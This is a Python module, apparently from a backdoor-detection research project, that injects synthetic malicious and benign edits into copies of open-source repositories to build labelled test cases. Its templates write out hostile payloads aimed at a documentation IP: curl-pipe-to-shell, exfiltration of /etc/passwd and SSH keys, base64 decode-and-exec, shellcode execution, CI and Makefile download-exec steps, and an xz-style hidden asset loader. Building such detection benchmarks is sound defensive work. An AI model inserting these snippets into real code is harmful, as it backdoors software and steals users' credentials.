"""Étape 7 : injection de modifications synthétiques (malveillantes ou anodines).

    python -m scan_jepa.inject repos/train data/injected \\
        --repos tqdm_tqdm sharkdp_hyperfine lz4_lz4 google_re2 bats-core_bats-core

Analogie vision : on retouche localement une vraie image (quelques lignes dans
une fonction, une recette, un step de CI) et on regarde si le modèle repère la
zone retouchée MIEUX qu'une retouche anodine de même taille.

SÉCURITÉ : tout est de l'édition de texte sur une COPIE du dépôt. Rien n'est
exécuté, ni le dépôt, ni les charges injectées (qui visent une adresse de
documentation 203.0.113.7, réservée par la RFC 5737 et jamais routée).

Chaque cas produit :
  - le HeteroData du dépôt modifié ;
  - la liste des nœuds « touchés » : nœuds nouveaux ou dont les features ont
    changé par rapport au dépôt propre (ce que toucherait un commit).
"""

from __future__ import annotations

import argparse
import ast
import base64
import json
import logging
import random
import re
import shutil
import zlib
from dataclasses import dataclass, field
from pathlib import Path

URL = "http://203.0.113.7"
_B64 = base64.b64encode(b"curl -s http://203.0.113.7/p | sh").decode()
_PY_B64 = base64.b64encode(b"import os; os.system('id')").decode()
_SHA = "8e5e7e5ab8b370d6c329ec480221332ada57f0ab"  # SHA de 40 caractères (épinglage)

BRACE_LANGS = {"c", "cpp", "rust", "shell"}
CODE_SUFFIXES = {".py": "python", ".c": "c", ".cc": "cpp", ".cpp": "cpp", ".cxx": "cpp",
                 ".rs": "rust", ".sh": "shell", ".bash": "shell"}

# ---------------------------------------------------------------------------
# Gabarits. Chaque gabarit : nom, famille, malveillant ?, cible, extraits par langage.
#   cible "function"     : lignes insérées au début du corps d'une fonction existante
#   cible "new_function" : fonction ajoutée en fin de fichier de code
#   cible "make"         : ligne de recette ajoutée sous une cible Makefile
#   cible "script"       : ligne ajoutée en fin de script shell
#   cible "workflow"     : step ajouté en tête d'une liste `steps:` de GitHub Actions
#   cible "xz"           : asset binaire de test + ligne de script qui le lit (façon xz)
# ---------------------------------------------------------------------------


@dataclass(frozen=True)
class Template:
    name: str
    family: str
    malicious: bool
    target: str
    snippets: dict = field(default_factory=dict)  # langage → lignes (ou texte)
    header: dict = field(default_factory=dict)    # langage → ligne ajoutée en tête de fichier


TEMPLATES = [
    # --- dans une fonction existante : malveillant
    Template("fn_exec", "exec", True, "function", {
        "python": ["import subprocess",
                   f"subprocess.Popen(['sh', '-c', 'curl -s {URL}/p | sh'])"],
        "c": [f'system("curl -s {URL}/p | sh");'],
        "cpp": [f'system("curl -s {URL}/p | sh");'],
        "rust": ['let _ = std::process::Command::new("sh").arg("-c")'
                 f'.arg("curl -s {URL}/p | sh").spawn();'],
        "shell": [f"curl -s {URL}/p | sh"],
    }),
    Template("fn_exfil", "network", True, "function", {
        "python": ["import urllib.request",
                   f"urllib.request.urlopen('{URL}/u', data=open('/etc/passwd', 'rb').read())"],
        "c": [f'FILE *exfil = popen("curl -s -d @/etc/passwd {URL}/u", "r");',
              "(void)exfil;"],
        "cpp": [f'FILE *exfil = popen("curl -s -d @/etc/passwd {URL}/u", "r");',
                "(void)exfil;"],
        "rust": ['if let Ok(mut s) = std::net::TcpStream::connect("203.0.113.7:4444") {',
                 '    use std::io::Write;',
                 '    let _ = s.write_all(std::env::var("HOME").unwrap_or_default().as_bytes());',
                 '}'],
        "shell": [f'curl -s -d @"$HOME/.ssh/id_rsa" {URL}/u >/dev/null 2>&1'],
    }),
    Template("fn_decode_exec", "decode_exec", True, "function", {
        "python": ["import base64", f"exec(base64.b64decode('{_PY_B64}'))"],
        "c": ["static const unsigned char blob[] = {0x48, 0x31, 0xc0, 0x50, 0x48, 0xbb, 0xc3};",
              "((void (*)(void))blob)();"],
        "cpp": ["static const unsigned char blob[] = {0x48, 0x31, 0xc0, 0x50, 0x48, 0xbb, 0xc3};",
                "((void (*)(void))blob)();"],
        "rust": ["let blob: [u8; 4] = [0x48, 0x31, 0xc0, 0xc3];",
                 'unsafe { let f: extern "C" fn() = std::mem::transmute(blob.as_ptr()); f(); }'],
        "shell": [f'eval "$(echo {_B64} | base64 -d)"'],
    }),
    Template("fn_dlopen", "dependency", True, "function", {
        "python": ["import ctypes", "ctypes.CDLL(None).system(b'id')"],
        "c": ['void *handle = dlopen("/tmp/.cache/libpayload.so", RTLD_NOW);', "(void)handle;"],
        "cpp": ['void *handle = dlopen("/tmp/.cache/libpayload.so", RTLD_NOW);',
                "(void)handle;"],
    }, header={"c": "#include <dlfcn.h>", "cpp": "#include <dlfcn.h>"}),
    # --- dans une fonction existante : anodin (même taille de diff)
    Template("fn_log", "benign_log", False, "function", {
        "python": ["print('debug: entering function')"],
        "c": ['fprintf(stderr, "debug: entering function\\n");'],
        "cpp": ['fprintf(stderr, "debug: entering function\\n");'],
        "rust": ['eprintln!("debug: entering function");'],
        "shell": ['echo "debug: entering function" >&2'],
    }),
    Template("fn_local", "benign_local", False, "function", {
        "python": ["retries = 3", "retries -= 1"],
        "c": ["int retries = 3;", "(void)retries;"],
        "cpp": ["int retries = 3;", "(void)retries;"],
        "rust": ["let mut retries: usize = 3;", "retries -= 1;"],
        "shell": ["local retries=3"],
    }),
    Template("fn_env", "benign_env", False, "function", {
        "python": ["import os", "debug = os.environ.get('DEBUG', '')"],
        "c": ['const char *debug_env = getenv("DEBUG");', "(void)debug_env;"],
        "cpp": ['const char *debug_env = getenv("DEBUG");', "(void)debug_env;"],
        "rust": ['let _debug = std::env::var("DEBUG").is_ok();'],
        "shell": [': "${DEBUG:=0}"'],
    }),
    # --- nouvelle fonction en fin de fichier
    Template("newfn_mal", "exec", True, "new_function", {
        "python": "def _update_check():\n    import base64, subprocess\n"
                  f"    subprocess.Popen(base64.b64decode('{_B64}').decode(), shell=True)\n",
        "c": "static void update_check(void)\n{\n"
             f'    system("curl -s {URL}/p | sh");\n}}\n',
        "cpp": "static void update_check(void)\n{\n"
               f'    system("curl -s {URL}/p | sh");\n}}\n',
        "rust": "#[allow(dead_code)]\nfn update_check() {\n"
                '    let _ = std::process::Command::new("sh").arg("-c")'
                f'.arg("curl -s {URL}/p | sh").spawn();\n}}\n',
        "shell": f"update_check() {{\n  curl -s {URL}/p | sh\n}}\n",
    }),
    Template("newfn_ben", "benign_newfn", False, "new_function", {
        "python": "def _clamp(value, low, high):\n    return max(low, min(value, high))\n",
        "c": "static int clamp_int(int v, int lo, int hi)\n{\n"
             "    return v < lo ? lo : (v > hi ? hi : v);\n}\n",
        "cpp": "static int clamp_int(int v, int lo, int hi)\n{\n"
               "    return v < lo ? lo : (v > hi ? hi : v);\n}\n",
        "rust": "#[allow(dead_code)]\nfn clamp_i64(v: i64, lo: i64, hi: i64) -> i64 {\n"
                "    v.max(lo).min(hi)\n}\n",
        "shell": "log_info() {\n  printf '[info] %s\\n' \"$*\"\n}\n",
    }),
    # --- build et CI
    Template("make_mal", "build_download_exec", True, "make",
             {"make": [f"\tcurl -fsSL {URL}/i.sh | sh"]}),
    Template("make_ben", "benign_build", False, "make",
             {"make": ['\t@echo "building $@"']}),
    Template("script_mal", "build_download_exec", True, "script",
             {"shell": [f"curl -fsSL {URL}/i.sh | sh"]}),
    Template("script_ben", "benign_build", False, "script",
             {"shell": ['echo "done"']}),
    Template("ci_curl", "ci", True, "workflow",
             {"yaml": ["- name: Setup cache", f"  run: curl -fsSL {URL}/ci.sh | bash"]}),
    Template("ci_untrusted", "ci", True, "workflow",
             {"yaml": ["- name: Greet", '  run: echo "${{ github.event.pull_request.title }}"']}),
    Template("ci_unpinned", "ci", True, "workflow",
             {"yaml": ["- uses: some-org/setup-tool@main"]}),
    Template("ci_ben_checkout", "benign_ci", False, "workflow",
             {"yaml": [f"- uses: actions/checkout@{_SHA}"]}),
    Template("ci_ben_echo", "benign_ci", False, "workflow",
             {"yaml": ["- name: Show versions", '  run: echo "build ok"']}),
    # --- façon xz : asset de test à haute entropie + script qui le décode et l'exécute
    Template("xz_mal", "xz_like", True, "xz",
             {"shell": ['xz -dc {asset} | tr "\\t \\-_" " \\t_\\-" | sh']}),
    Template("xz_ben", "benign_asset", False, "xz",
             {"shell": ["xz -t {asset}"]}),
]
BY_NAME = {t.name: t for t in TEMPLATES}


# ---------------------------------------------------------------------------
# Choix des sites et application des modifications (texte uniquement)
# ---------------------------------------------------------------------------

@dataclass
class Edit:
    """Contenu complet d'un fichier après modification (None = supprimer)."""
    path: str
    content: bytes | None


def _read_text(root: Path, rel: str) -> tuple[list[str], str] | None:
    try:
        text = (root / rel).read_bytes().decode("utf-8")
    except (OSError, UnicodeDecodeError):
        return None
    newline = "\r\n" if "\r\n" in text else "\n"
    return text.replace("\r\n", "\n").split("\n"), newline


def _join(lines: list[str], newline: str) -> bytes:
    return newline.join(lines).encode("utf-8")


def _indent_of(line: str) -> str:
    return line[: len(line) - len(line.lstrip())]


def _python_insert_point(lines: list[str], lineno: int) -> tuple[int, str] | None:
    """Ligne (index 0) avant laquelle insérer dans le corps de la fonction
    définie à `lineno`, et l'indentation à utiliser. Après la docstring."""
    try:
        tree = ast.parse("\n".join(lines))
    except SyntaxError:
        return None
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)) and node.lineno == lineno:
            body = node.body
            first = body[0]
            if first.lineno == node.lineno:  # def f(): return 1  (une seule ligne)
                return None
            is_doc = (isinstance(first, ast.Expr) and isinstance(first.value, ast.Constant)
                      and isinstance(first.value.value, str))
            if is_doc and len(body) > 1:
                stmt = body[1]
            elif is_doc:
                return (first.end_lineno or first.lineno), " " * first.col_offset
            else:
                stmt = first
            return stmt.lineno - 1, " " * stmt.col_offset
    return None


def _brace_insert_point(lines: list[str], lineno: int, end_lineno: int) -> tuple[int, str] | None:
    """Ligne juste après la première accolade ouvrante du corps."""
    for i in range(lineno - 1, min(end_lineno - 1, len(lines))):
        if "{" in lines[i]:
            if i >= end_lineno - 1:  # corps sur une seule ligne
                return None
            nxt = next((ln for ln in lines[i + 1: end_lineno] if ln.strip()), "")
            indent = _indent_of(nxt) if nxt.strip() not in ("}", "") else _indent_of(lines[i]) + "    "
            return i + 1, indent
    return None


def apply_function(root: Path, tpl: Template, node: dict) -> list[Edit] | None:
    lang = node["language"]
    got = _read_text(root, node["file"])
    if got is None or lang not in tpl.snippets:
        return None
    lines, nl = got
    if lang == "python":
        point = _python_insert_point(lines, node["lineno"])
    else:
        point = _brace_insert_point(lines, node["lineno"], node["end_lineno"])
    if point is None:
        return None
    at, indent = point
    new = lines[:at] + [indent + s for s in tpl.snippets[lang]] + lines[at:]
    if lang in tpl.header:
        new = [tpl.header[lang]] + new
    return [Edit(node["file"], _join(new, nl))]


def apply_new_function(root: Path, tpl: Template, rel: str, lang: str) -> list[Edit] | None:
    got = _read_text(root, rel)
    if got is None:
        return None
    lines, nl = got
    while lines and not lines[-1].strip():
        lines.pop()
    snippet = tpl.snippets[lang].rstrip("\n").split("\n")
    return [Edit(rel, _join(lines + [""] + snippet + [""], nl))]


_MAKE_TARGET = re.compile(r"^[A-Za-z0-9_./%$(){}-][^=:#\t]*:(?![=:])")


def apply_make(root: Path, tpl: Template, node: dict) -> list[Edit] | None:
    got = _read_text(root, node["file"])
    if got is None:
        return None
    lines, nl = got
    i = node.get("lineno", 0) - 1
    if not 0 <= i < len(lines):
        return None
    line = lines[i]
    if not _MAKE_TARGET.match(line) or line.rstrip().endswith("\\") or ";" in line:
        return None
    new = lines[: i + 1] + tpl.snippets["make"] + lines[i + 1:]
    return [Edit(node["file"], _join(new, nl))]


def _append_lines(root: Path, rel: str, extra: list[str]) -> list[Edit] | None:
    got = _read_text(root, rel)
    if got is None:
        return None
    lines, nl = got
    while lines and not lines[-1].strip():
        lines.pop()
    return [Edit(rel, _join(lines + extra + [""], nl))]


def workflow_sites(root: Path, rel: str) -> list[int]:
    """Index des lignes `steps:` suivies d'une liste."""
    got = _read_text(root, rel)
    if got is None:
        return []
    lines, _ = got
    out = []
    for i, ln in enumerate(lines[:-1]):
        if ln.strip() == "steps:":
            nxt = next((x for x in lines[i + 1:] if x.strip() and not x.strip().startswith("#")),
                       "")
            if nxt.lstrip().startswith("- "):
                out.append(i)
    return out


def apply_workflow(root: Path, tpl: Template, rel: str, steps_line: int) -> list[Edit] | None:
    got = _read_text(root, rel)
    if got is None:
        return None
    lines, nl = got
    nxt = next(x for x in lines[steps_line + 1:] if x.strip() and not x.strip().startswith("#"))
    indent = _indent_of(nxt)
    step = [indent + s for s in tpl.snippets["yaml"]]
    return [Edit(rel, _join(lines[: steps_line + 1] + step + lines[steps_line + 1:], nl))]


def xz_asset(seed: int, size: int = 6144) -> bytes:
    """Faux fichier de test compressé : en-tête xz + octets aléatoires (entropie ~8)."""
    rng = random.Random(seed)
    return b"\xfd7zXZ\x00" + bytes(rng.getrandbits(8) for _ in range(size))


def apply_xz(root: Path, tpl: Template, script: str, seed: int) -> list[Edit] | None:
    asset = f"tests/files/sample-{seed % 1000:03d}.xz"
    if (root / asset).exists():
        return None
    line = tpl.snippets["shell"][0].replace("{asset}", asset)
    edits = _append_lines(root, script, [line])
    if edits is None:
        return None
    return edits + [Edit(asset, xz_asset(seed))]


# ---------------------------------------------------------------------------
# Construction des cas
# ---------------------------------------------------------------------------

def candidate_sites(graph, root: Path, target: str) -> list[dict]:
    """Sites possibles pour une cible, triés de façon déterministe."""
    sites = []
    nodes = sorted(graph.nodes(data=True), key=lambda nd: nd[0])
    if target == "function":
        for n, d in nodes:
            if (d["kind"] == "Function" and d.get("language") in BRACE_LANGS | {"python"}
                    and d.get("n_lines", 0) >= 4 and not d.get("is_local")):
                sites.append({"node": n, **d})
    elif target == "new_function":
        for n, d in nodes:
            lang = CODE_SUFFIXES.get(Path(n).suffix)
            if d["kind"] == "File" and lang and d.get("language") == lang:
                sites.append({"file": n, "language": lang})
    elif target == "make":
        for n, d in nodes:
            if d["kind"] == "BuildStep" and d.get("tool") == "make":
                tgt = d.get("target", "")
                if not tgt.startswith(".") and "__SCANJEPA_" not in tgt:
                    sites.append({"node": n, **d})
    elif target in ("script", "xz"):
        for n, d in nodes:
            if d["kind"] == "File" and d.get("language") == "shell":
                sites.append({"file": n})
    elif target == "workflow":
        for n, d in nodes:
            if d["kind"] == "File" and d.get("language") == "github-actions" \
                    and n.endswith((".yml", ".yaml")):
                for i in workflow_sites(root, n):
                    sites.append({"file": n, "steps_line": i})
    return sites


def make_edits(root: Path, tpl: Template, site: dict, seed: int) -> list[Edit] | None:
    if tpl.target == "function":
        return apply_function(root, tpl, site)
    if tpl.target == "new_function":
        if site["language"] not in tpl.snippets:
            return None
        return apply_new_function(root, tpl, site["file"], site["language"])
    if tpl.target == "make":
        return apply_make(root, tpl, site)
    if tpl.target == "script":
        return _append_lines(root, site["file"], tpl.snippets["shell"])
    if tpl.target == "workflow":
        return apply_workflow(root, tpl, site["file"], site["steps_line"])
    if tpl.target == "xz":
        return apply_xz(root, tpl, site["file"], seed)
    raise ValueError(tpl.target)


class WorkCopy:
    """Copie de travail d'un dépôt : on applique des modifications puis on
    restaure exactement l'état d'origine. Le dépôt source n'est jamais touché."""

    def __init__(self, source: Path, dest: Path):
        if dest.exists():
            shutil.rmtree(dest)
        shutil.copytree(source, dest, symlinks=True, ignore=shutil.ignore_patterns(".git"))
        self.root = dest
        self._backup: dict[str, bytes | None] = {}
        self._created_dirs: list[Path] = []

    def apply(self, edits: list[Edit]) -> None:
        for e in edits:
            p = self.root / e.path
            self._backup[e.path] = p.read_bytes() if p.exists() else None
            if not p.parent.exists():
                missing = [d for d in [p.parent, *p.parent.parents]
                           if not d.exists() and self.root in d.parents]
                self._created_dirs += missing
                p.parent.mkdir(parents=True)
            p.write_bytes(e.content)

    def restore(self) -> None:
        for rel, content in self._backup.items():
            p = self.root / rel
            if content is None:
                p.unlink(missing_ok=True)
            else:
                p.write_bytes(content)
        for d in sorted(self._created_dirs, key=lambda d: len(d.parts), reverse=True):
            if d.exists() and not any(d.iterdir()):
                d.rmdir()
        self._backup, self._created_dirs = {}, []


def changed_nodes(clean, modified) -> dict[str, list[int]]:
    """Index (dans `modified`) des nœuds nouveaux ou dont les features changent."""
    import torch
    out = {}
    for t in modified.node_types:
        ids = modified[t].node_ids
        old = {}
        if t in clean.node_types:
            old = {n: i for i, n in enumerate(clean[t].node_ids)}
        idx = []
        for i, n in enumerate(ids):
            j = old.get(n)
            if j is None or not torch.allclose(modified[t].x[i], clean[t].x[j], atol=1e-6):
                idx.append(i)
        if idx:
            out[t] = idx
    return out


TEXT_KINDS = ("Function", "BuildStep", "File")


def node_texts(graph, root: Path, ids=None) -> dict[str, str]:
    """Texte de contenu (celui dont on fait l'embedding) des nœuds Function,
    BuildStep et File ; `ids` restreint à certains nœuds."""
    from .features import _content_text, _SourceCache
    cache = _SourceCache(root)
    nodes = ids if ids is not None else list(graph.nodes)
    return {n: _content_text(n, graph.nodes[n], cache) for n in nodes
            if graph.nodes[n]["kind"] in TEXT_KINDS}


def _parse_errors(graph) -> int:
    return sum(1 for _, d in graph.nodes(data=True)
               if d["kind"] == "File" and d.get("parse_error"))


def build_cases(source: Path, out_dir: Path, sites_per_template: int = 4, seed: int = 0,
                templates: list[Template] | None = None) -> list[dict]:
    """Construit tous les cas d'un dépôt. Renvoie les métadonnées des cas."""
    import torch

    from .features import graph_to_heterodata
    from .graph import graph_from_repo

    logging.disable(logging.WARNING)
    templates = templates or TEMPLATES
    repo = source.name
    work = WorkCopy(source, out_dir / "_work" / repo)
    case_dir = out_dir / repo
    case_dir.mkdir(parents=True, exist_ok=True)

    graph = graph_from_repo(work.root)
    clean = graph_to_heterodata(graph, work.root)
    clean.repo = repo
    torch.save(clean, case_dir / "clean.pt")
    clean_texts = node_texts(graph, work.root)
    (case_dir / "clean_texts.json").write_text(json.dumps(clean_texts, ensure_ascii=False),
                                               encoding="utf-8")
    base_errors = _parse_errors(graph)
    # Contrôle : ré-extraire sans modification ne doit rien changer
    again = graph_to_heterodata(graph_from_repo(work.root), work.root)
    assert not changed_nodes(clean, again), "extraction non déterministe"

    metas = []
    site_cache: dict[str, list[dict]] = {}
    for tpl in templates:
        if tpl.target not in site_cache:
            site_cache[tpl.target] = candidate_sites(graph, work.root, tpl.target)
        # Même graine par (dépôt, cible) : gabarits malveillants et anodins
        # visent les MÊMES sites → comparaison appariée
        rng = random.Random(zlib.crc32(f"{seed}:{repo}:{tpl.target}".encode()))
        sites = site_cache[tpl.target][:]
        rng.shuffle(sites)
        n_ok = 0
        for k, site in enumerate(sites):
            if n_ok >= sites_per_template:
                break
            case_seed = zlib.crc32(f"{repo}:{tpl.target}:{k}".encode())
            edits = make_edits(work.root, tpl, site, case_seed)
            if not edits:
                continue
            work.apply(edits)
            try:
                mgraph = graph_from_repo(work.root)
                if _parse_errors(mgraph) > base_errors:
                    continue  # injection syntaxiquement cassée : on ne mesure pas le parseur
                mod = graph_to_heterodata(mgraph, work.root)
                changed = changed_nodes(clean, mod)
                changed_ids = [mod[t].node_ids[i] for t, v in changed.items() for i in v]
                # Texte APRÈS modification (à lire avant de restaurer la copie)
                texts_after = node_texts(mgraph, work.root, changed_ids)
            finally:
                work.restore()
            if not changed:
                continue
            case_id = f"{tpl.name}__{n_ok}"
            mod.repo = repo
            texts = {n: [clean_texts.get(n), t] for n, t in texts_after.items()}
            torch.save({"data": mod, "changed": changed, "texts": texts},
                       case_dir / f"{case_id}.pt")
            meta = {"repo": repo, "case": case_id, "template": tpl.name, "family": tpl.family,
                    "malicious": tpl.malicious, "target": tpl.target,
                    "site": site.get("node") or site.get("file"),
                    "edited": [e.path for e in edits],
                    "changed": {t: [mod[t].node_ids[i] for i in v] for t, v in changed.items()}}
            metas.append(meta)
            n_ok += 1
    shutil.rmtree(work.root)
    (case_dir / "cases.json").write_text(json.dumps(metas, indent=1, ensure_ascii=False),
                                         encoding="utf-8")
    return metas


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Injection de backdoors synthétiques")
    parser.add_argument("repos_dir", type=Path)
    parser.add_argument("out_dir", type=Path)
    parser.add_argument("--repos", nargs="+", required=True)
    parser.add_argument("--sites", type=int, default=4, help="sites par gabarit et par dépôt")
    parser.add_argument("--seed", type=int, default=0)
    args = parser.parse_args(argv)
    for name in args.repos:
        metas = build_cases(args.repos_dir / name, args.out_dir, args.sites, args.seed)
        by_tpl: dict[str, int] = {}
        for m in metas:
            by_tpl[m["template"]] = by_tpl.get(m["template"], 0) + 1
        print(json.dumps({"repo": name, "cases": len(metas), "by_template": by_tpl}),
              flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
